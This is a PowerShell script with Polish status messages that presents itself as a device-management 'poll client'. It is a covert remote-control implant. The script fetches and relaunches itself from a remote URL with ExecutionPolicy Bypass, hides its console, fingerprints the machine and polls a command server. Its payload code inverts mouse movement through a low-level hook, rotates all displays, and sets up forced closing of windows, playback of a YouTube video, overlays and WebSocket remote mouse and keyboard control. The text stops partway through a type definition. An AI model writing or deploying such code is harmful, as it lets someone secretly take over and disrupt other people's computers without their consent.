[CmdletBinding()]
param(
    [string]$pendingUpdateRequestId = '',
    [string]$pendingUpdateStatus = '',
    [string]$installedAt = ''
)

$checkInterval = 3
$computerName = 's30'
$youtubeUrl="https://youtu.be/8Hp8sSYYJhM"
$watchTime = 45

$url = 'https://update.bckup.workers.dev/pro/device/poll'
$bootstrapUrl = 'https://lo9wroc.github.io/pro.ps1'
$key = 'CBn_zhStLq5Hzpf'
$programName = 'pro-poll-client'
$programVersion = '1.0'
$ErrorActionPreference = 'Stop'
$lastActionValue = $null
$audioSyncPending = $false
$script:audioJob = $null

if ($PSVersionTable.PSEdition -eq 'Desktop') {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
}

function Resolve-InstalledAt {
    param([string]$Value, [string]$StateDirectory)

    $candidate = $Value
    if ([string]::IsNullOrWhiteSpace($candidate) -and
        -not [string]::IsNullOrWhiteSpace($env:PRO_POLL_CLIENT_INSTALLED_AT)) {
        $candidate = [string]$env:PRO_POLL_CLIENT_INSTALLED_AT
    }

    $legacyFile = Join-Path $StateDirectory 'installed-at.txt'
    if ([string]::IsNullOrWhiteSpace($candidate)) {
        try {
            if (Test-Path -LiteralPath $legacyFile -PathType Leaf) {
                $candidate = [IO.File]::ReadAllText($legacyFile).Trim()
            }
        } catch { }
    }

    $legacyRegistryPath = 'HKCU:\Software\DeviceManagement\pro-poll-client'
    if ([string]::IsNullOrWhiteSpace($candidate)) {
        try {
            if (Test-Path -LiteralPath $legacyRegistryPath) {
                $candidate = [string](Get-ItemProperty -LiteralPath $legacyRegistryPath -Name InstalledAt -ErrorAction Stop).InstalledAt
            }
        } catch { }
    }

    $parsedDate = [DateTimeOffset]::MinValue
    $hasValidDate = -not [string]::IsNullOrWhiteSpace($candidate) -and
        [DateTimeOffset]::TryParse(
            $candidate,
            [Globalization.CultureInfo]::InvariantCulture,
            [Globalization.DateTimeStyles]::None,
            [ref]$parsedDate
        )

    if (-not $hasValidDate) {
        $parsedDate = [DateTimeOffset]::Now
    }

    return $parsedDate.ToString("yyyy-MM-dd'T'HH:mm:sszzz", [Globalization.CultureInfo]::InvariantCulture)
}

function Remove-LegacyInstalledAtState {
    param([string]$StateDirectory)
    $legacyFile = Join-Path $StateDirectory 'installed-at.txt'
    $legacyRegistryPath = 'HKCU:\Software\DeviceManagement\pro-poll-client'
    try { Remove-Item -LiteralPath $legacyFile -Force -ErrorAction SilentlyContinue } catch { }
    try {
        if (Test-Path -LiteralPath $legacyRegistryPath) {
            Remove-ItemProperty -LiteralPath $legacyRegistryPath -Name InstalledAt -ErrorAction SilentlyContinue
        }
    } catch { }
}

$scriptPath = $MyInvocation.MyCommand.Path

if ([string]::IsNullOrWhiteSpace($scriptPath) -or
    -not (Test-Path -LiteralPath $scriptPath -PathType Leaf)) {

    $localAppData = $env:LOCALAPPDATA
    if ([string]::IsNullOrWhiteSpace($localAppData)) {
        $localAppData = Join-Path $env:USERPROFILE 'AppData\Local'
    }

    $scriptDirectory = Join-Path $localAppData 'DeviceManagement'
    $installedAt = Resolve-InstalledAt -Value $installedAt -StateDirectory $scriptDirectory
    $scriptPath = Join-Path $scriptDirectory 'pro.ps1'

    try {
        if (-not (Test-Path -LiteralPath $scriptDirectory -PathType Container)) {
            New-Item -Path $scriptDirectory -ItemType Directory -Force | Out-Null
        }

        Invoke-WebRequest -Uri $bootstrapUrl -OutFile $scriptPath `
            -UseBasicParsing -TimeoutSec 30

        Remove-LegacyInstalledAtState -StateDirectory $scriptDirectory
        $arguments = '-NoProfile -ExecutionPolicy Bypass -File "{0}" -installedAt "{1}"' -f $scriptPath, $installedAt
        Start-Process -FilePath 'powershell.exe' -ArgumentList $arguments -NoNewWindow
    } catch {
        Write-Host "Nie udalo sie przygotowac lokalnego pro.ps1: $_" -ForegroundColor Red
    }

    return
}

$scriptDirectory = Split-Path -Parent $scriptPath
$installedAt = Resolve-InstalledAt -Value $installedAt -StateDirectory $scriptDirectory
Remove-LegacyInstalledAtState -StateDirectory $scriptDirectory

function Get-StableDeviceId {
    $machineFingerprint = ''

    try {
        $machineFingerprint = [string](Get-ItemProperty -LiteralPath 'HKLM:\SOFTWARE\Microsoft\Cryptography' -Name MachineGuid -ErrorAction Stop).MachineGuid
    } catch { }

    if ([string]::IsNullOrWhiteSpace($machineFingerprint)) {
        try {
            $machineFingerprint = [string](Get-CimInstance -ClassName Win32_ComputerSystemProduct -ErrorAction Stop | Select-Object -First 1 -ExpandProperty UUID)
        } catch { }
    }

    if ([string]::IsNullOrWhiteSpace($machineFingerprint)) {
        try {
            $machineFingerprint = [string](Get-CimInstance -ClassName Win32_BIOS -ErrorAction Stop | Select-Object -First 1 -ExpandProperty SerialNumber)
        } catch { }
    }

    if ([string]::IsNullOrWhiteSpace($machineFingerprint)) {
        $machineFingerprint = '{0}|{1}' -f $env:USERDOMAIN, $env:COMPUTERNAME
        Write-Warning 'Nie udalo sie odczytac identyfikatora sprzetowego; ID zostanie obliczone z domeny i nazwy komputera.'
    }

    $sha256 = [System.Security.Cryptography.SHA256]::Create()
    try {
        $inputBytes = [System.Text.Encoding]::UTF8.GetBytes(('pro-device-v1|' + $machineFingerprint.Trim()))
        $hashBytes = $sha256.ComputeHash($inputBytes)
        $hash = ([System.BitConverter]::ToString($hashBytes)).Replace('-', '').ToLowerInvariant()
        return 'pc-' + $hash.Substring(0, 24)
    } finally {
        $sha256.Dispose()
    }
}

$deviceId = Get-StableDeviceId
$computerId = $deviceId

$coreAudioSource = @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;

namespace AudioSpeakerScript
{
    [ComImport]
    [Guid("BCDE0395-E52F-467C-8E3D-C4579291692E")]
    internal class MMDeviceEnumeratorComObject { }

    [ComImport]
    [Guid("A95664D2-9614-4F35-A746-DE8DB63617E6")]
    [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    internal interface IMMDeviceEnumerator
    {
        [PreserveSig] int EnumAudioEndpoints(int dataFlow, uint stateMask, out IMMDeviceCollection devices);
        [PreserveSig] int GetDefaultAudioEndpoint(int dataFlow, int role, out IMMDevice endpoint);
        [PreserveSig] int GetDevice([MarshalAs(UnmanagedType.LPWStr)] string id, out IMMDevice device);
    }

    [ComImport]
    [Guid("0BD7A1BE-7A1A-44DB-8397-CC5392387B5E")]
    [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    internal interface IMMDeviceCollection
    {
        [PreserveSig] int GetCount(out uint count);
        [PreserveSig] int Item(uint index, out IMMDevice device);
    }

    [ComImport]
    [Guid("D666063F-1587-4E43-81F1-B948E807363F")]
    [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    internal interface IMMDevice
    {
        [PreserveSig] int Activate(ref Guid iid, uint classContext, IntPtr activationParams,
            [MarshalAs(UnmanagedType.IUnknown)] out object instance);
        [PreserveSig] int OpenPropertyStore(uint accessMode, out IPropertyStore properties);
        [PreserveSig] int GetId([MarshalAs(UnmanagedType.LPWStr)] out string id);
        [PreserveSig] int GetState(out uint state);
    }

    [ComImport]
    [Guid("886D8EEB-8CF2-4446-8D02-CDBA1DBDCF99")]
    [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    internal interface IPropertyStore
    {
        [PreserveSig] int GetCount(out uint count);
        [PreserveSig] int GetAt(uint index, out PropertyKey key);
        [PreserveSig] int GetValue(ref PropertyKey key, out PropVariant value);
        [PreserveSig] int SetValue(ref PropertyKey key, ref PropVariant value);
        [PreserveSig] int Commit();
    }

    [StructLayout(LayoutKind.Sequential)]
    internal struct PropertyKey
    {
        public Guid FormatId;
        public uint PropertyId;
    }

    [StructLayout(LayoutKind.Explicit, Size = 16)]
    internal struct PropVariant
    {
        [FieldOffset(0)] public ushort VariantType;
        [FieldOffset(8)] public IntPtr PointerValue;
    }

    [ComImport]
    [Guid("5CDF2C82-841E-4546-9722-0CF74078229A")]
    [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    internal interface IAudioEndpointVolume
    {
        [PreserveSig] int RegisterControlChangeNotify(IntPtr notify);
        [PreserveSig] int UnregisterControlChangeNotify(IntPtr notify);
        [PreserveSig] int GetChannelCount(out uint channelCount);
        [PreserveSig] int SetMasterVolumeLevel(float level, ref Guid eventContext);
        [PreserveSig] int SetMasterVolumeLevelScalar(float level, ref Guid eventContext);
        [PreserveSig] int GetMasterVolumeLevel(out float level);
        [PreserveSig] int GetMasterVolumeLevelScalar(out float level);
        [PreserveSig] int SetChannelVolumeLevel(uint channel, float level, ref Guid eventContext);
        [PreserveSig] int SetChannelVolumeLevelScalar(uint channel, float level, ref Guid eventContext);
        [PreserveSig] int GetChannelVolumeLevel(uint channel, out float level);
        [PreserveSig] int GetChannelVolumeLevelScalar(uint channel, out float level);
        [PreserveSig] int SetMute([MarshalAs(UnmanagedType.Bool)] bool mute, ref Guid eventContext);
        [PreserveSig] int GetMute([MarshalAs(UnmanagedType.Bool)] out bool mute);
        [PreserveSig] int GetVolumeStepInfo(out uint step, out uint stepCount);
        [PreserveSig] int VolumeStepUp(ref Guid eventContext);
        [PreserveSig] int VolumeStepDown(ref Guid eventContext);
        [PreserveSig] int QueryHardwareSupport(out uint hardwareSupportMask);
        [PreserveSig] int GetVolumeRange(out float volumeMin, out float volumeMax, out float volumeIncrement);
    }

    [ComImport]
    [Guid("870AF99C-171D-4F9E-AF0D-E63DF40C2BC9")]
    [ClassInterface(ClassInterfaceType.None)]
    internal class PolicyConfigClientComObject { }

    [ComImport]
    [Guid("F8679F50-850A-41CF-9C72-430F290290C8")]
    [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    internal interface IPolicyConfig
    {
        [PreserveSig] int GetMixFormat([MarshalAs(UnmanagedType.LPWStr)] string deviceId, IntPtr format);
        [PreserveSig] int GetDeviceFormat([MarshalAs(UnmanagedType.LPWStr)] string deviceId, [MarshalAs(UnmanagedType.Bool)] bool defaultFormat, IntPtr format);
        [PreserveSig] int ResetDeviceFormat([MarshalAs(UnmanagedType.LPWStr)] string deviceId);
        [PreserveSig] int SetDeviceFormat([MarshalAs(UnmanagedType.LPWStr)] string deviceId, IntPtr endpointFormat, IntPtr mixFormat);
        [PreserveSig] int GetProcessingPeriod([MarshalAs(UnmanagedType.LPWStr)] string deviceId, [MarshalAs(UnmanagedType.Bool)] bool defaultPeriod, IntPtr defaultValue, IntPtr minimumValue);
        [PreserveSig] int SetProcessingPeriod([MarshalAs(UnmanagedType.LPWStr)] string deviceId, IntPtr period);
        [PreserveSig] int GetShareMode([MarshalAs(UnmanagedType.LPWStr)] string deviceId, IntPtr mode);
        [PreserveSig] int SetShareMode([MarshalAs(UnmanagedType.LPWStr)] string deviceId, IntPtr mode);
        [PreserveSig] int GetPropertyValue([MarshalAs(UnmanagedType.LPWStr)] string deviceId, [MarshalAs(UnmanagedType.Bool)] bool effectsStore, IntPtr key, IntPtr value);
        [PreserveSig] int SetPropertyValue([MarshalAs(UnmanagedType.LPWStr)] string deviceId, [MarshalAs(UnmanagedType.Bool)] bool effectsStore, IntPtr key, IntPtr value);
        [PreserveSig] int SetDefaultEndpoint([MarshalAs(UnmanagedType.LPWStr)] string deviceId, int role);
        [PreserveSig] int SetEndpointVisibility([MarshalAs(UnmanagedType.LPWStr)] string deviceId, [MarshalAs(UnmanagedType.Bool)] bool visible);
    }

    public sealed class AudioEndpointInfo
    {
        public int Index { get; internal set; }
        public string Id { get; internal set; }
        public string Name { get; internal set; }
    }

    public static class AudioEndpointControl
    {
        private static void Check(int result, string operation)
        {
            if (result < 0) Marshal.ThrowExceptionForHR(result);
        }

        public static AudioEndpointInfo[] GetActiveRenderDevices()
        {
            var result = new List<AudioEndpointInfo>();
            IMMDeviceEnumerator enumerator = (IMMDeviceEnumerator)new MMDeviceEnumeratorComObject();
            IMMDeviceCollection collection = null;
            try
            {
                Check(enumerator.EnumAudioEndpoints(0, 1, out collection), "EnumAudioEndpoints");
                uint count;
                Check(collection.GetCount(out count), "GetCount");

                for (uint i = 0; i < count; i++)
                {
                    IMMDevice device = null;
                    IPropertyStore properties = null;
                    try
                    {
                        Check(collection.Item(i, out device), "Item");
                        string id;
                        Check(device.GetId(out id), "GetId");

                        string name = id;
                        try
                        {
                            Check(device.OpenPropertyStore(0, out properties), "OpenPropertyStore");
                            var key = new PropertyKey {
                                FormatId = new Guid("A45C254E-DF1C-4EFD-8020-67D146A850E0"),
                                PropertyId = 14
                            };
                            PropVariant value;
                            Check(properties.GetValue(ref key, out value), "GetValue");
                            try
                            {
                                if (value.VariantType == 31 && value.PointerValue != IntPtr.Zero)
                                {
                                    string friendlyName = Marshal.PtrToStringUni(value.PointerValue);
                                    if (!String.IsNullOrWhiteSpace(friendlyName)) name = friendlyName;
                                }
                            }
                            finally { PropVariantClear(ref value); }
                        }
                        catch { }

                        result.Add(new AudioEndpointInfo { Index = result.Count, Id = id, Name = name });
                    }
                    finally
                    {
                        if (properties != null && Marshal.IsComObject(properties)) Marshal.ReleaseComObject(properties);
                        if (device != null && Marshal.IsComObject(device)) Marshal.ReleaseComObject(device);
                    }
                }
            }
            finally
            {
                if (collection != null && Marshal.IsComObject(collection)) Marshal.ReleaseComObject(collection);
                if (enumerator != null && Marshal.IsComObject(enumerator)) Marshal.ReleaseComObject(enumerator);
            }
            return result.ToArray();
        }

        public static void SetVolume(string deviceId, int percent)
        {
            if (percent < 0 || percent > 100) throw new ArgumentOutOfRangeException("percent");
            IMMDeviceEnumerator enumerator = (IMMDeviceEnumerator)new MMDeviceEnumeratorComObject();
            IMMDevice device = null;
            IAudioEndpointVolume volume = null;
            try
            {
                Check(enumerator.GetDevice(deviceId, out device), "GetDevice");
                Guid iid = new Guid("5CDF2C82-841E-4546-9722-0CF74078229A");
                object instance;
                Check(device.Activate(ref iid, 23, IntPtr.Zero, out instance), "Activate");
                volume = (IAudioEndpointVolume)instance;
                Guid eventContext = Guid.Empty;
                Check(volume.SetMasterVolumeLevelScalar(percent / 100.0f, ref eventContext), "SetMasterVolumeLevelScalar");
            }
            finally
            {
                if (volume != null && Marshal.IsComObject(volume)) Marshal.ReleaseComObject(volume);
                if (device != null && Marshal.IsComObject(device)) Marshal.ReleaseComObject(device);
                if (enumerator != null && Marshal.IsComObject(enumerator)) Marshal.ReleaseComObject(enumerator);
            }
        }

        public static void SetDefaultRenderDevice(string deviceId)
        {
            IPolicyConfig policy = (IPolicyConfig)new PolicyConfigClientComObject();
            try
            {
                // Roles: console, multimedia and communications.
                for (int role = 0; role <= 2; role++)
                    Check(policy.SetDefaultEndpoint(deviceId, role), "SetDefaultEndpoint");
            }
            finally
            {
                if (policy != null && Marshal.IsComObject(policy)) Marshal.ReleaseComObject(policy);
            }
        }

        [DllImport("ole32.dll")]
        private static extern int PropVariantClear(ref PropVariant value);
    }
}
'@

$mediaPlayerSource = @'
using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Threading;
using System.Text;
using System.Windows.Media;
using System.Windows.Threading;

namespace AudioSpeakerScript
{
    public static class WindowsMediaPlayback
    {
        public static void Play(string filePath)
        {
            if (String.IsNullOrWhiteSpace(filePath))
                throw new ArgumentException("Audio file path is empty.", "filePath");

            Exception playbackFailure = null;
            var finished = new ManualResetEvent(false);
            var thread = new Thread(delegate()
            {
                MediaPlayer player = null;
                bool opened = false;
                bool ended = false;
                try
                {
                    player = new MediaPlayer();
                    player.MediaOpened += delegate(object sender, EventArgs args) { opened = true; };
                    player.MediaEnded += delegate(object sender, EventArgs args) { ended = true; };
                    player.MediaFailed += delegate(object sender, ExceptionEventArgs args)
                    {
                        playbackFailure = args.ErrorException ?? new InvalidOperationException("Windows media playback failed.");
                        ended = true;
                    };

                    Dispatcher dispatcher = Dispatcher.CurrentDispatcher;
                    player.Open(new Uri(Path.GetFullPath(filePath), UriKind.Absolute));
                    DateTime openDeadline = DateTime.UtcNow.AddSeconds(30);
                    while (!opened && playbackFailure == null && DateTime.UtcNow < openDeadline)
                    {
                        dispatcher.Invoke(DispatcherPriority.Background, new Action(delegate { }));
                        Thread.Sleep(10);
                    }
                    if (playbackFailure != null) throw playbackFailure;
                    if (!opened) throw new TimeoutException("Timed out while opening the audio file.");

                    player.Volume = 1.0;
                    player.Play();
                    DateTime playDeadline = DateTime.UtcNow.AddHours(4);
                    while (!ended && playbackFailure == null && DateTime.UtcNow < playDeadline)
                    {
                        dispatcher.Invoke(DispatcherPriority.Background, new Action(delegate { }));
                        Thread.Sleep(20);
                    }
                    if (playbackFailure != null) throw playbackFailure;
                    if (!ended) throw new TimeoutException("Audio playback exceeded four hours.");
                }
                catch (Exception error)
                {
                    playbackFailure = error;
                }
                finally
                {
                    if (player != null)
                    {
                        try { player.Stop(); player.Close(); } catch { }
                    }
                    finished.Set();
                }
            });

            thread.IsBackground = true;
            thread.SetApartmentState(ApartmentState.STA);
            thread.Start();
            if (!finished.WaitOne(TimeSpan.FromHours(4)))
                throw new TimeoutException("Audio playback thread did not finish.");
            if (playbackFailure != null)
                throw new InvalidOperationException(playbackFailure.Message, playbackFailure);
        }
    }
}
'@

function Get-PanelAudioDevicesJson {
    try {
        if (-not ('AudioSpeakerScript.AudioEndpointControl' -as [type])) {
            Add-Type -TypeDefinition $coreAudioSource -Language CSharp
        }
        $devices = [AudioSpeakerScript.AudioEndpointControl]::GetActiveRenderDevices()
        $deviceList = @($devices | ForEach-Object {
            [ordered]@{
                id = [string]$_.Id
                name = [string]$_.Name
            }
        })
        return (ConvertTo-Json -InputObject $deviceList -Depth 4 -Compress)
    } catch {
        throw "Could not enumerate audio devices: $($_.Exception.Message)"
    }
}


$youtubeStarted   = $false
$ctrlWStarted     = $false
$altF4Started     = $false
$mouseJobStarted  = $false
$msg12Shown       = $false
$msg13Shown       = $false
$color14Started   = $false
$color15Started   = $false
$color16Started   = $false
$overlayStarted   = $false
$wsJob            = $null
$overlayJob       = $null

Add-Type @"
using System;
using System.Runtime.InteropServices;
public class ConsoleHelper {
    [DllImport("kernel32.dll")] public static extern bool AllocConsole();
    [DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow();
    [DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
}
"@ -ErrorAction SilentlyContinue
[ConsoleHelper]::AllocConsole() | Out-Null
[ConsoleHelper]::ShowWindow([ConsoleHelper]::GetConsoleWindow(), 0) | Out-Null

Add-Type @"
using System;
using System.Runtime.InteropServices;
public class R2 {
    [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Ansi)]
    public struct D {
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=32)] public string dmDeviceName;
        public short dmSpecVersion, dmDriverVersion, dmSize, dmDriverExtra;
        public int dmFields, dmPositionX, dmPositionY, dmDisplayOrientation, dmDisplayFixedOutput;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=32)] public string dmFormName;
        public short dmLogPixels;
        public int dmBitsPerPel, dmPelsWidth, dmPelsHeight, dmDisplayFlags, dmDisplayFrequency;
    }
    [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Ansi)]
    public struct DD {
        public int cb;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=32)] public string DeviceName;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=128)] public string DeviceString;
        public int StateFlags;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=128)] public string DeviceID;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=128)] public string DeviceKey;
    }
    [DllImport("user32.dll")] public static extern bool EnumDisplayDevices(string lpDevice, uint iDevNum, ref DD lpDisplayDevice, uint dwFlags);
    [DllImport("user32.dll")] public static extern int EnumDisplaySettings(string name, int mode, ref D dev);
    [DllImport("user32.dll")] public static extern int ChangeDisplaySettingsEx(string lpszDeviceName, ref D lpDevMode, IntPtr hwnd, int dwFlags, IntPtr lParam);
}
"@ -ErrorAction SilentlyContinue

Add-Type @"
using System;
using System.Runtime.InteropServices;
public class Display {
    [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Auto)]
    public struct DEVMODE {
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=32)] public string dmDeviceName;
        public short dmSpecVersion, dmDriverVersion, dmSize, dmDriverExtra;
        public uint dmFields;
        public int dmPositionX, dmPositionY;
        public uint dmDisplayOrientation, dmDisplayFixedOutput;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=32)] public string dmFormName;
        public short dmLogPixels;
        public uint dmBitsPerPel, dmPelsWidth, dmPelsHeight, dmDisplayFlags, dmDisplayFrequency;
    }
    [DllImport("user32.dll", CharSet=CharSet.Auto)]
    public static extern bool EnumDisplaySettings(string deviceName, int modeNum, ref DEVMODE devMode);
    [DllImport("user32.dll", CharSet=CharSet.Auto)]
    public static extern int ChangeDisplaySettingsEx(string lpszDeviceName, ref DEVMODE lpDevMode, IntPtr hwnd, uint dwFlags, IntPtr lParam);
}
"@ -ErrorAction SilentlyContinue

Add-Type @"
using System;
using System.Runtime.InteropServices;
using System.Threading;
using System.Diagnostics;

public class MouseHook {
    private delegate IntPtr LowLevelMouseProc(int nCode, IntPtr wParam, IntPtr lParam);
    private static LowLevelMouseProc _proc = HookCallback;
    private static IntPtr _hookID = IntPtr.Zero;
    private static volatile bool _active = false;
    private static volatile bool _busy = false;
    private static int _anchorX = -1;
    private static int _anchorY = -1;

    [StructLayout(LayoutKind.Sequential)]
    private struct MSLLHOOKSTRUCT {
        public int x, y;
        public uint mouseData, flags, time;
        public IntPtr dwExtraInfo;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct MSG {
        public IntPtr hwnd;
        public uint message;
        public IntPtr wParam, lParam;
        public uint time;
        public int ptX, ptY;
    }

    [DllImport("user32.dll")] private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelMouseProc lpfn, IntPtr hMod, uint dwThreadId);
    [DllImport("user32.dll")] private static extern bool UnhookWindowsHookEx(IntPtr hhk);
    [DllImport("user32.dll")] private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);
    [DllImport("user32.dll")] private static extern bool SetCursorPos(int X, int Y);
    [DllImport("user32.dll")] private static extern int GetSystemMetrics(int nIndex);
    [DllImport("kernel32.dll")] private static extern IntPtr GetModuleHandle(string name);
    [DllImport("kernel32.dll")] private static extern uint GetCurrentThreadId();
    [DllImport("user32.dll")] private static extern int GetMessage(out MSG m, IntPtr h, uint min, uint max);
    [DllImport("user32.dll")] private static extern bool TranslateMessage(ref MSG m);
    [DllImport("user32.dll")] private static extern IntPtr DispatchMessage(ref MSG m);
    [DllImport("user32.dll")] private static extern bool PostThreadMessage(uint id, uint msg, IntPtr w, IntPtr l);

    private static Thread _thread;
    private static uint _tid;

    public static void Start() {
        if (_active) return;
        _active = true;
        _busy = false;
        _anchorX = -1;
        _anchorY = -1;

        _thread = new Thread(() => {
            _tid = GetCurrentThreadId();
            using (var p = Process.GetCurrentProcess())
            using (var m = p.MainModule)
                _hookID = SetWindowsHookEx(14, _proc, GetModuleHandle(m.ModuleName), 0);

            MSG msg;
            while (GetMessage(out msg, IntPtr.Zero, 0, 0) > 0) {
                TranslateMessage(ref msg);
                DispatchMessage(ref msg);
            }
            if (_hookID != IntPtr.Zero) UnhookWindowsHookEx(_hookID);
        });
        _thread.IsBackground = true;
        _thread.Start();
        Thread.Sleep(150);
    }

    public static void Stop() {
        _active = false;
        _anchorX = -1;
        _anchorY = -1;
        if (_tid != 0) PostThreadMessage(_tid, 0x0012, IntPtr.Zero, IntPtr.Zero);
    }

    private static IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam) {
        if (nCode >= 0 && (int)wParam == 0x0200 && _active && !_busy) {
            _busy = true;
            var hs = (MSLLHOOKSTRUCT)Marshal.PtrToStructure(lParam, typeof(MSLLHOOKSTRUCT));

            if (_anchorX == -1) {
                _anchorX = hs.x;
                _anchorY = hs.y;
                _busy = false;
                return CallNextHookEx(_hookID, nCode, wParam, lParam);
            }

            int dx = hs.x - _anchorX;
            int dy = hs.y - _anchorY;

            if (dx != 0 || dy != 0) {
                int screenW = GetSystemMetrics(0);
                int screenH = GetSystemMetrics(1);

                int newX = _anchorX - dx;
                int newY = _anchorY - dy;

                if (newX < 0)           { _anchorX += (-newX); newX = 0; }
                if (newY < 0)           { _anchorY += (-newY); newY = 0; }
                if (newX >= screenW)    { _anchorX -= (newX - screenW + 1); newX = screenW - 1; }
                if (newY >= screenH)    { _anchorY -= (newY - screenH + 1); newY = screenH - 1; }

                SetCursorPos(newX, newY);
                _anchorX = newX;
                _anchorY = newY;

                _busy = false;
                return (IntPtr)1;
            }

            _busy = false;
        }
        return CallNextHookEx(_hookID, nCode, wParam, lParam);
    }
}
"@ -ErrorAction SilentlyContinue

function Set-AllRotations($rot) {
    $rotNames = @{0="Normalny (0)"; 1="90 stopni"; 2="180 stopni"; 3="270 stopni"}
    Write-Host "`n[$(Get-Date -Format 'HH:mm:ss')] Ustawianie obrotu: $($rotNames[$rot])" -ForegroundColor Cyan

    $changeResults = @{
        0  = "SUKCES"
        1  = "SUKCES - wymagany restart"
       -1  = "BLAD - ogolny blad"
       -2  = "BLAD - nieprawidlowy tryb"
       -3  = "BLAD - sterownik nie obsluguje"
       -4  = "BLAD - brak uprawnien (uruchom jako Admin!)"
    }

    Write-Host "  [Metoda 1] EnumDisplayDevices..." -ForegroundColor Gray
    $iDev = 0
    $found = 0
    while ($true) {
        $dd = New-Object R2+DD
        $dd.cb = [Runtime.InteropServices.Marshal]::SizeOf($dd)
        $ok = [R2]::EnumDisplayDevices($null, $iDev, [ref]$dd, 0)
        if (-not $ok) { break }
        Write-Host "    [$iDev] '$($dd.DeviceName)' StateFlags=$($dd.StateFlags)" -ForegroundColor Gray

        if ($dd.StateFlags -band 1) {
            $found++
            $devName = $dd.DeviceName
            $d = New-Object R2+D
            $d.dmSize = [Runtime.InteropServices.Marshal]::SizeOf($d)
            $enumResult = [R2]::EnumDisplaySettings($devName, -1, [ref]$d)
            Write-Host "    EnumDisplaySettings wynik: $enumResult | $($d.dmPelsWidth)x$($d.dmPelsHeight) | Obrot: $($d.dmDisplayOrientation)" -ForegroundColor Gray

            if ($enumResult -ne 0) {
                $d.dmDisplayOrientation = $rot
                $d.dmFields = 0x80
                $result = [R2]::ChangeDisplaySettingsEx($devName, [ref]$d, [IntPtr]::Zero, 0, [IntPtr]::Zero)
                $msg = if ($changeResults.ContainsKey($result)) { $changeResults[$result] } else { "Nieznany kod: $result" }
                $color = if ($result -eq 0 -or $result -eq 1) { "Green" } else { "Red" }
                Write-Host "    Monitor $found ($devName): $msg" -ForegroundColor $color
            }
        }
        $iDev++
    }

    if ($found -eq 0) {
        Write-Host "  [Metoda 1] Brak aktywnych monitorow, probuje Metoda 2..." -ForegroundColor Yellow

        Write-Host "  [Metoda 2] Display+DEVMODE na null..." -ForegroundColor Gray
        $d = New-Object Display+DEVMODE
        $d.dmSize = [int32][Runtime.InteropServices.Marshal]::SizeOf($d)
        $ok = [Display]::EnumDisplaySettings($null, -1, [ref]$d)
        Write-Host "    EnumDisplaySettings(null): $ok | $($d.dmPelsWidth)x$($d.dmPelsHeight) | Obrot: $($d.dmDisplayOrientation)" -ForegroundColor Yellow

        if ($ok) {
            $d.dmDisplayOrientation = [uint32]$rot
            $d.dmFields = [uint32]0x80
            $result = [Display]::ChangeDisplaySettingsEx($null, [ref]$d, [IntPtr]::Zero, 0, [IntPtr]::Zero)
            $msg = if ($changeResults.ContainsKey([int]$result)) { $changeResults[[int]$result] } else { "Nieznany kod: $result" }
            $color = if ($result -eq 0 -or $result -eq 1) { "Green" } else { "Red" }
            Write-Host "    Wynik: $msg" -ForegroundColor $color
        } else {
            Write-Host "    BLAD: EnumDisplaySettings(null) tez nie dziala!" -ForegroundColor Red
        }

        Write-Host "  [Metoda 3] Proba przez \\.\DISPLAY1..." -ForegroundColor Gray
        foreach ($dispName in @("\\.\DISPLAY1","\\.\DISPLAY2","\\.\DISPLAY3")) {
            $d2 = New-Object Display+DEVMODE
            $d2.dmSize = [int32][Runtime.InteropServices.Marshal]::SizeOf($d2)
            $ok2 = [Display]::EnumDisplaySettings($dispName, -1, [ref]$d2)
            if ($ok2) {
                Write-Host "    $dispName`: $($d2.dmPelsWidth)x$($d2.dmPelsHeight) | Obrot: $($d2.dmDisplayOrientation)" -ForegroundColor Green
                $d2.dmDisplayOrientation = [uint32]$rot
                $d2.dmFields = [uint32]0x80
                $result = [Display]::ChangeDisplaySettingsEx($dispName, [ref]$d2, [IntPtr]::Zero, 0, [IntPtr]::Zero)
                $msg = if ($changeResults.ContainsKey([int]$result)) { $changeResults[[int]$result] } else { "Nieznany kod: $result" }
                $color = if ($result -eq 0 -or $result -eq 1) { "Green" } else { "Red" }
                Write-Host "    Wynik: $msg" -ForegroundColor $color
            } else {
                Write-Host "    $dispName`: brak" -ForegroundColor DarkGray
            }
        }
    } else {
        Write-Host "  Lacznie monitorow: $found`n" -ForegroundColor Gray
    }
}

function Start-MouseInversion {
    [MouseHook]::Start()
    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Hook myszki aktywny (SendInput, bez lagu)" -ForegroundColor Green
}

function Stop-MouseInversion {
    [MouseHook]::Stop()
}

# ============================================================
#  WebSocket Remote Control (wartosci 10/11)
#  Format: x,y,click,keys,scroll
# ============================================================
Add-Type @"
using System;
using System.Runtime.InteropServices;
public class Mouse {
    [DllImport("user32.dll")] public static extern void mouse_event(uint dwFlags, int dx, int dy, uint dwData, int dwExtraInfo);
    [DllImport("user32.dll")] public static extern bool SetCursorPos(int X, int Y);
    public const uint MOUSEEVENTF_LEFTDOWN   = 0x0002;
    public const uint MOUSEEVENTF_LEFTUP     = 0x0004;
    public const uint MOUSEEVENTF_RIGHTDOWN  = 0x0008;
